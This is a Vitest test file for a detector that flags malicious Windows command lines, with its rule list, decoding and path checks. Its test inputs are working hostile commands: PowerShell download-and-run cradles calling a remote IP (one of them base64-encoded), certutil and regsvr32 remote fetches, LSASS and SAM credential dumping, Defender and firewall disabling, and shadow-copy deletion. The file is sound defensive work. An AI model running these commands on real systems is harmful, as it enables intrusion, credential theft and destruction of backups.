import { describe, expect, it } from 'vitest';
import { analyzeImagePath, analyzeWinCommand, classifyPath, decodeBase64Text, expandSystemVars, mergeFindings, normalizeWin, splitCommand, WIN_RULE_INFO } from './winCommand';

const ids = (cmd: string) => analyzeWinCommand(cmd).findings.map((f) => f.rule);
const has = (cmd: string, id: string) => expect(ids(cmd)).toContain(`win.${id}`);
const lacks = (cmd: string, id: string) => expect(ids(cmd)).not.toContain(`win.${id}`);

// UTF-16LE base64 vectors made with: base64.b64encode(text.encode('utf-16le'))
const ENC_WHOAMI = 'dwBoAG8AYQBtAGkA'; // "whoami"
const ENC_IEX = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8ANAA1AC4AMwAzAC4AMwAyAC4AMQA1ADYALwBhAC4AcABzADEAIgApAA=='; // IEX (New-Object Net.WebClient).DownloadString("http://45.33.32.156/a.ps1")
const B64_UTF8 = 'SW52b2tlLUV4cHJlc3Npb24gImNhbGMi'; // Invoke-Expression "calc"

describe('rule list', () => {
  it('gives every rule a why and an innocent explanation, and unique ids', () => {
    const seen = new Set<string>();
    for (const r of WIN_RULE_INFO) {
      expect(r.id).toMatch(/^win\.[a-z0-9-]+$/);
      expect(seen.has(r.id)).toBe(false);
      seen.add(r.id);
      expect(r.why.length).toBeGreaterThan(30);
      expect(r.benign.length).toBeGreaterThan(15);
      expect(r.title.length).toBeGreaterThan(5);
    }
    expect(WIN_RULE_INFO.length).toBeGreaterThanOrEqual(35);
  });
  it('contains no MITRE ATT&CK identifiers', () => {
    for (const r of WIN_RULE_INFO) expect(`${r.title} ${r.why} ${r.benign}`).not.toMatch(/\bT1\d{3}(?:\.\d{3})?\b/);
  });
});

describe('normalizeWin', () => {
  it('folds en/em dashes and collapses whitespace', () => {
    expect(normalizeWin('powershell \u2013enc   AAAA\r\n\u2014nop')).toBe('powershell -enc AAAA -nop');
  });
});

describe('PowerShell launch style', () => {
  it('flags encoded commands in every accepted spelling', () => {
    for (const flag of ['-e', '-ec', '-en', '-enc', '-EncodedCommand', '-encodedc', '/', ''].slice(0, 6)) has(`powershell.exe -NoP ${flag} ${ENC_WHOAMI}`, 'ps-encoded');
    has(`pwsh -\u2013`.replace('-\u2013', '\u2013enc ') + ENC_WHOAMI, 'ps-encoded');
  });
  it('does not treat -ExecutionPolicy or a short value as an encoded command', () => {
    lacks('powershell -ExecutionPolicy Bypass -File a.ps1', 'ps-encoded');
    lacks('powershell -e', 'ps-encoded');
    lacks(`notpowershell -enc ${ENC_WHOAMI}`, 'ps-encoded');
  });
  it('decodes -EncodedCommand as UTF-16LE and reports what is inside', () => {
    const a = analyzeWinCommand(`powershell -nop -w hidden -enc ${ENC_IEX}`);
    expect(a.decoded).toHaveLength(1);
    expect(a.decoded[0].via).toBe('-EncodedCommand');
    expect(a.decoded[0].text).toBe('IEX (New-Object Net.WebClient).DownloadString("http://45.33.32.156/a.ps1")');
    // findings from the decoded text are merged into the result
    expect(a.findings.map((f) => f.rule)).toEqual(expect.arrayContaining(['win.ps-encoded', 'win.ps-download-exec', 'win.ps-hidden-window']));
  });
  it('decodes a plain base64 string given to FromBase64String (UTF-8)', () => {
    const a = analyzeWinCommand(`[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${B64_UTF8}')) | iex`);
    expect(a.decoded[0]).toMatchObject({ via: 'FromBase64String', text: 'Invoke-Expression "calc"' });
  });
  it('does not show decoded text for binary data or invalid base64', () => {
    expect(decodeBase64Text('AAECAwQFBgcICQoLDA0ODw==')).toBeNull();
    expect(decodeBase64Text('!!!notbase64!!!')).toBeNull();
    expect(decodeBase64Text('QQ==')).toBeNull(); // too short to judge
    const bin = analyzeWinCommand('powershell -enc AAECAwQFBgcICQoLDA0ODw==');
    expect(bin.decoded).toEqual([]);
    expect(bin.undecoded).toBe(1);
  });
  it('follows a block encoded inside a block, to a depth limit', () => {
    const inner = `powershell -enc ${ENC_WHOAMI}`;
    const outer = Buffer.from(inner, 'utf16le').toString('base64');
    const a = analyzeWinCommand(`powershell -enc ${outer}`);
    expect(a.decoded.map((d) => d.depth)).toEqual([1, 2]);
    expect(a.decoded[1].text).toBe('whoami');
    expect(analyzeWinCommand(`powershell -enc ${outer}`, { maxDepth: 1 }).decoded).toHaveLength(1);
  });
  it('flags hidden window, policy bypass and the v2 downgrade, in abbreviated forms', () => {
    has('powershell -w hidden -c x', 'ps-hidden-window');
    has('powershell -WindowStyle Hidden -c x', 'ps-hidden-window');
    has('powershell -win h -c x', 'ps-hidden-window');
    has('Start-Process calc -WindowStyle Hidden', 'ps-hidden-window');
    lacks('powershell -w normal -c x', 'ps-hidden-window');
    has('powershell -ep bypass -f a.ps1', 'ps-policy-bypass');
    has('powershell -ExecutionPolicy Unrestricted -f a.ps1', 'ps-policy-bypass');
    lacks('powershell -ExecutionPolicy RemoteSigned -f a.ps1', 'ps-policy-bypass');
    has('powershell -version 2 -c x', 'ps-version-downgrade');
    has('powershell.exe -v 2.0 -c x', 'ps-version-downgrade');
    lacks('powershell -version 5 -c x', 'ps-version-downgrade');
  });
  it('flags download-and-run in both orders and a trailing pipe to iex', () => {
    has("IEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156/a')", 'ps-download-exec');
    has("iwr http://45.33.32.156/a -UseBasicParsing | iex", 'ps-download-exec');
    has("(irm https://example.org/x.ps1) | Invoke-Expression", 'ps-download-exec');
    lacks("Invoke-WebRequest https://example.org/file.zip -OutFile f.zip", 'ps-download-exec');
    has("Invoke-WebRequest https://example.org/file.zip -OutFile f.zip", 'ps-download-file');
    lacks('Get-ChildItem | Out-File x.txt', 'ps-download-file');
  });
  it('flags AMSI tampering, in-memory loading, decode routines and compressed payloads', () => {
    has("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", 'ps-amsi-tamper');
    has('[System.Reflection.Assembly]::Load($bytes)', 'ps-memory-load');
    has('Add-Type -MemberDefinition \'[DllImport("kernel32")] public static extern IntPtr VirtualAlloc(...)\'', 'ps-memory-load');
    has("[Convert]::FromBase64String($s)", 'ps-decode-routine');
    has('$a -bxor 0x23', 'ps-decode-routine');
    has("$s = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('AAAA'), [IO.Compression.CompressionMode]::Decompress)", 'ps-compressed-payload');
    lacks('Get-Process | Sort CPU', 'ps-decode-routine');
  });
  it('sees through backtick and caret obfuscation, and flags the obfuscation itself', () => {
    has("I`E`X (New-Object Net.WebClient).Down`loadString('http://45.33.32.156/a')", 'ps-download-exec');
    has('p^o^w^e^r^s^h^e^l^l -enc ' + ENC_WHOAMI, 'ps-encoded');
    has('c^m^d /c whoami', 'cmd-obfuscation');
    has('%COMSPEC:~-7,3% /c whoami', 'cmd-obfuscation');
    lacks('cmd /c echo %PATH:x%', 'cmd-obfuscation');
  });
});

describe('living-off-the-land binaries', () => {
  it('certutil', () => {
    has('certutil -urlcache -split -f http://45.33.32.156/a.exe a.exe', 'certutil-abuse');
    has('certutil.exe -decode in.b64 out.exe', 'certutil-abuse');
    lacks('certutil -store my', 'certutil-abuse');
  });
  it('bitsadmin and msiexec', () => {
    has('bitsadmin /transfer j http://45.33.32.156/a C:\\a.exe', 'bitsadmin-abuse');
    has('bitsadmin /SetNotifyCmdLine j c:\\a.exe NUL', 'bitsadmin-abuse');
    lacks('bitsadmin /list', 'bitsadmin-abuse');
    has('msiexec /q /i http://45.33.32.156/a.msi', 'msiexec-remote');
    lacks('msiexec /i C:\\x\\a.msi /qn', 'msiexec-remote');
  });
  it('mshta and script hosts', () => {
    has('mshta http://45.33.32.156/a.hta', 'mshta-remote');
    has('mshta vbscript:Execute("x")(window.close)', 'mshta-remote');
    lacks('mshta C:\\apps\\tool.hta', 'mshta-remote');
    has('mshta C:\\apps\\tool.hta', 'script-host');
    has('wscript //B C:\\x\\a.vbs', 'script-host');
    has('cscript.exe //nologo run.js', 'script-host');
    lacks('cscript //h:cscript', 'script-host');
  });
  it('regsvr32 and rundll32', () => {
    has('regsvr32 /s /n /u /i:http://45.33.32.156/a.sct scrobj.dll', 'regsvr32-scriptlet');
    lacks('regsvr32 /s C:\\x\\a.dll', 'regsvr32-scriptlet');
    has('rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";x', 'rundll32-proxy');
    has('rundll32 url.dll,FileProtocolHandler http://a', 'rundll32-proxy');
    lacks('rundll32 shell32.dll,Control_RunDLL desk.cpl', 'rundll32-proxy');
  });
  it('wmic', () => {
    has('wmic /node:10.0.0.5 process call create "cmd /c x"', 'wmic-abuse');
    has('wmic os get /format:"http://45.33.32.156/a.xsl"', 'wmic-abuse');
    lacks('wmic os get caption', 'wmic-abuse');
  });
  it('proxy execution utilities and remote-exec tools', () => {
    has('C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe a.xml', 'proxy-exec-lolbin');
    has('InstallUtil.exe /logfile= /LogToConsole=false /U a.exe', 'proxy-exec-lolbin');
    lacks('notmsbuild.txt', 'proxy-exec-lolbin');
    has('psexec \\\\10.0.0.5 -s cmd', 'remote-exec-tool');
    has('PsExec64.exe -accepteula', 'remote-exec-tool');
  });
  it('double extension', () => {
    has('C:\\Users\\a\\Downloads\\invoice.pdf.exe', 'double-extension');
    lacks('C:\\Users\\a\\Downloads\\invoice.pdf', 'double-extension');
  });
});

describe('locations', () => {
  it('flags files run from user-writable folders, in env-var and literal form', () => {
    has('%TEMP%\\a.exe', 'exec-user-writable');
    has('C:\\Users\\bob\\AppData\\Roaming\\x\\upd.exe /s', 'exec-user-writable');
    has('C:\\Users\\Public\\run.bat', 'exec-user-writable');
    has('C:\\Windows\\Temp\\a.dll', 'exec-user-writable');
    has('C:\\ProgramData\\x\\a.ps1', 'exec-user-writable');
    lacks('C:\\Windows\\System32\\cmd.exe /c dir', 'exec-user-writable');
    lacks('C:\\Program Files\\App\\a.exe', 'exec-user-writable');
    lacks('C:\\Users\\bob\\AppData\\Roaming\\x\\notes.txt', 'exec-user-writable');
  });
  it('flags network shares and not local paths', () => {
    has('\\\\fileserver\\netlogon\\logon.bat', 'remote-path-exec');
    lacks('C:\\a\\b.exe', 'remote-path-exec');
    lacks('\\\\fileserver\\share\\readme.txt', 'remote-path-exec');
  });
  it('flags system-process names outside the Windows folder only', () => {
    has('"C:\\Users\\bob\\AppData\\svchost.exe" -k x', 'masquerade');
    has('C:\\svchost.exe', 'masquerade');
    has('%APPDATA%\\lsass.exe', 'masquerade');
    lacks('C:\\Windows\\System32\\svchost.exe -k netsvcs', 'masquerade');
    lacks('%SystemRoot%\\system32\\svchost.exe -k netsvcs', 'masquerade');
    lacks('C:\\Windows\\explorer.exe', 'masquerade');
    lacks('C:\\Tools\\mysvchost.exe', 'masquerade');
  });
});

describe('persistence', () => {
  it('scheduled tasks, services, registry, startup folder, WMI', () => {
    has('schtasks /create /tn x /tr c:\\a.exe /sc onlogon', 'persist-schtasks');
    has('Register-ScheduledTask -TaskName x -Action $a', 'persist-schtasks');
    lacks('schtasks /query', 'persist-schtasks');
    has('sc create evil binPath= c:\\a.exe', 'persist-service');
    has('sc \\\\host config svc binpath= c:\\a.exe', 'persist-service');
    lacks('sc query spooler', 'persist-service');
    has('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d c:\\a.exe', 'persist-registry');
    has('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe" /v Debugger /d cmd.exe', 'persist-registry');
    lacks('reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'persist-registry');
    has('copy a.exe "C:\\Users\\x\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.exe"', 'persist-startup-folder');
    has('$f = Set-WmiInstance -Class __EventFilter', 'persist-wmi');
  });
});

describe('defence evasion and impact', () => {
  it('Defender tampering', () => {
    has('Set-MpPreference -DisableRealtimeMonitoring $true', 'defender-tamper');
    has('Add-MpPreference -ExclusionPath C:\\Temp', 'defender-tamper');
    has('sc stop WinDefend', 'defender-tamper');
    has('net stop windefend', 'defender-tamper');
    has('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1', 'defender-tamper');
    lacks('Set-MpPreference -DisableRealtimeMonitoring $false', 'defender-tamper');
    lacks('Get-MpPreference', 'defender-tamper');
  });
  it('firewall, log clearing, backups', () => {
    has('netsh advfirewall set allprofiles state off', 'firewall-off');
    has('Set-NetFirewallProfile -Profile Domain -Enabled False', 'firewall-off');
    lacks('netsh advfirewall set allprofiles state on', 'firewall-off');
    has('wevtutil cl Security', 'log-clear');
    has('Clear-EventLog -LogName System', 'log-clear');
    has('fsutil usn deletejournal /d c:', 'log-clear');
    lacks('wevtutil qe Security', 'log-clear');
    has('vssadmin delete shadows /all /quiet', 'backup-destroy');
    has('wmic shadowcopy delete', 'backup-destroy');
    has('bcdedit /set {default} recoveryenabled no', 'backup-destroy');
    has('wbadmin delete catalog -quiet', 'backup-destroy');
    lacks('vssadmin list shadows', 'backup-destroy');
  });
  it('UAC, RDP, tunnels', () => {
    has('reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v LocalAccountTokenFilterPolicy /d 1', 'uac-weaken');
    has('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f', 'rdp-enable');
    has('netsh advfirewall firewall set rule group="remote desktop" new enable=Yes', 'rdp-enable');
    lacks('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f', 'rdp-enable');
    has('netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.5', 'tunnel-portproxy');
    has('plink.exe -ssh -R 3389:127.0.0.1:3389 user@host', 'tunnel-portproxy');
    has('ssh -N -R 8080:localhost:80 user@host', 'tunnel-portproxy');
    lacks('ssh user@host', 'tunnel-portproxy');
  });
  it('abused hosting services', () => {
    has('curl https://pastebin.com/raw/abc', 'suspicious-host');
    has('https://discord.com/api/webhooks/123/abc', 'suspicious-host');
    lacks('https://example.org/x', 'suspicious-host');
    lacks('notpastebin.com.example', 'suspicious-host');
  });
});

describe('credentials, accounts, discovery', () => {
  it('credential dumping and offensive tool names', () => {
    has('procdump -ma lsass.exe l.dmp', 'cred-dump');
    has('reg save HKLM\\SAM c:\\s.hiv', 'cred-dump');
    has('ntdsutil "ac i ntds" ifm "create full c:\\x" q q', 'cred-dump');
    has('Invoke-Mimikatz -DumpCreds', 'cred-dump');
    lacks('reg save HKCU\\Software\\x c:\\a.hiv', 'cred-dump');
    has('rundll32 C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\d.bin full', 'lsass-minidump');
    has('rundll32 comsvcs.dll #24 624 d.bin full', 'lsass-minidump');
    lacks('rundll32 comsvcs.dll,Other', 'lsass-minidump');
    has('C:\\Users\\x\\Downloads\\Rubeus.exe kerberoast', 'attack-tooling');
    lacks('C:\\Users\\x\\bloodhoundish.txt', 'attack-tooling');
  });
  it('account creation and discovery', () => {
    has('net user backup P@ss1 /add', 'account-add');
    has('net1 localgroup administrators backup /add', 'account-add');
    has('Add-LocalGroupMember -Group Administrators -Member x', 'account-add');
    lacks('net user backup', 'account-add');
    has('whoami /priv', 'recon-command');
    has('net group "domain admins" /domain', 'recon-command');
    lacks('whoami', 'recon-command');
  });
});

describe('analyzeWinCommand', () => {
  it('returns nothing for empty or benign input', () => {
    expect(analyzeWinCommand('').findings).toEqual([]);
    expect(analyzeWinCommand('C:\\Windows\\System32\\cleanmgr.exe /autoclean /d C:').findings).toEqual([]);
    expect(analyzeWinCommand('"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --no-startup-window').findings).toEqual([]);
  });
  it('orders findings by severity and reports truncation', () => {
    const a = analyzeWinCommand('whoami /priv & vssadmin delete shadows /all');
    expect(a.findings[0].rule).toBe('win.backup-destroy');
    expect(a.findings[0].severity).toBe('critical');
    const big = analyzeWinCommand('a '.repeat(100) + 'vssadmin delete shadows', { maxChars: 50 });
    expect(big.truncated).toBe(true);
    expect(big.findings).toEqual([]);
  });
  it('keeps a bounded match excerpt', () => {
    const a = analyzeWinCommand('certutil ' + 'x '.repeat(80) + '-urlcache');
    expect(a.findings[0].match.length).toBeLessThanOrEqual(160);
  });
});

describe('splitCommand', () => {
  it('handles quoted, unquoted-with-spaces and bare commands', () => {
    expect(splitCommand('"C:\\Program Files\\A B\\a.exe" /s /v')).toEqual({ exe: 'C:\\Program Files\\A B\\a.exe', args: '/s /v' });
    expect(splitCommand('C:\\Program Files\\A B\\a.exe /s')).toEqual({ exe: 'C:\\Program Files\\A B\\a.exe', args: '/s' });
    expect(splitCommand('cmd /c dir')).toEqual({ exe: 'cmd', args: '/c dir' });
    expect(splitCommand('powershell.exe -nop -c x')).toEqual({ exe: 'powershell.exe', args: '-nop -c x' });
    expect(splitCommand('  ')).toEqual({ exe: '', args: '' });
    expect(splitCommand('"unterminated')).toEqual({ exe: 'unterminated', args: '' });
  });
});

describe('path classification', () => {
  it('expands only system-wide variables', () => {
    expect(expandSystemVars('%SystemRoot%\\system32\\x.exe')).toBe('C:\\Windows\\system32\\x.exe');
    expect(expandSystemVars('%ProgramFiles(x86)%\\a')).toBe('C:\\Program Files (x86)\\a');
    expect(expandSystemVars('%APPDATA%\\a')).toBe('%APPDATA%\\a');
  });
  it('classifies locations', () => {
    const cls: [string, string][] = [
      ['C:\\Windows\\System32\\cmd.exe', 'system'],
      ['%SystemRoot%\\system32\\cmd.exe', 'system'],
      ['"C:\\Program Files (x86)\\A\\a.exe"', 'program-files'],
      ['C:\\Windows\\Temp\\a.exe', 'temp'],
      ['C:\\Users\\bob\\AppData\\Local\\Temp\\a.exe', 'temp'],
      ['%TEMP%\\a.exe', 'temp'],
      ['C:\\Users\\bob\\AppData\\Roaming\\a.exe', 'user-profile'],
      ['%APPDATA%\\a.exe', 'user-profile'],
      ['C:\\Users\\Public\\a.exe', 'public'],
      ['C:\\ProgramData\\a.exe', 'programdata'],
      ['C:\\$Recycle.Bin\\a.exe', 'staging'],
      ['C:\\PerfLogs\\a.exe', 'staging'],
      ['\\\\srv\\share\\a.exe', 'unc'],
      ['http://x/a.exe', 'url'],
      ['D:\\tools\\a.exe', 'other'],
      ['powershell.exe', 'relative'],
    ];
    for (const [p, c] of cls) expect(classifyPath(p), p).toBe(c);
  });
  it('analyzeImagePath judges location and name, never a bare name', () => {
    expect(analyzeImagePath('C:\\Users\\bob\\AppData\\Roaming\\svchost.exe').map((f) => f.rule).sort()).toEqual(['win.exec-user-writable', 'win.masquerade']);
    expect(analyzeImagePath('\\\\srv\\share\\a.exe').map((f) => f.rule)).toEqual(['win.remote-path-exec']);
    expect(analyzeImagePath('C:\\Docs\\a.pdf.exe').map((f) => f.rule)).toEqual(['win.double-extension']);
    expect(analyzeImagePath('C:\\Windows\\System32\\svchost.exe')).toEqual([]);
    expect(analyzeImagePath('powershell.exe')).toEqual([]);
    expect(analyzeImagePath('svchost.exe')).toEqual([]);
    expect(analyzeImagePath('')).toEqual([]);
  });
  it('mergeFindings keeps one per rule, highest severity first', () => {
    const a = analyzeImagePath('C:\\Users\\bob\\AppData\\Roaming\\svchost.exe');
    const b = analyzeWinCommand('vssadmin delete shadows').findings;
    const m = mergeFindings(a, b, a);
    expect(m.map((f) => f.rule)).toEqual(['win.backup-destroy', 'win.masquerade', 'win.exec-user-writable']);
  });
});

describe('hostile input', () => {
  const unit = [
    'powershell ', '-enc ', 'iex ', 'certutil ', 'mshta ', 'wmic ', 'netsh ', 'reg add ', 'C:\\Users\\a\\AppData\\', '\\\\h\\s\\', '^', '`', '%a:~', 'FromBase64String(', 'DeflateStream ', 'schtasks ', 'sc ', 'net user ', 'comsvcs ', '"C:\\', 'wevtutil ', 'bitsadmin ', 'regsvr32 ', 'rundll32 ', 'vssadmin ',
  ];
  it('stays fast on repeated rule-trigger fragments', () => {
    for (const u of unit) {
      const text = u.repeat(Math.ceil(19_000 / u.length));
      const t = performance.now();
      analyzeWinCommand(text);
      expect(performance.now() - t, u).toBeLessThan(1500);
    }
  });
  it('stays fast on near-miss strings with long gaps', () => {
    const gap = 'x'.repeat(250);
    const cases = [`powershell ${gap} -en`.repeat(70), `iex ${gap}`.repeat(70), `rundll32 ${gap}`.repeat(70), `"C:\\${gap}`.repeat(70), `wmic ${gap}`.repeat(70), `${'a'.repeat(19_000)}`, ` ${'\\'.repeat(19_000)}`];
    for (const c of cases) {
      const t = performance.now();
      analyzeWinCommand(c);
      expect(performance.now() - t).toBeLessThan(1500);
    }
  });
  it('decoding is bounded for many encoded blocks', () => {
    const many = `powershell -enc ${ENC_WHOAMI} `.repeat(500);
    const a = analyzeWinCommand(many);
    expect(a.decoded.length).toBeLessThanOrEqual(8 * 3);
  });
});
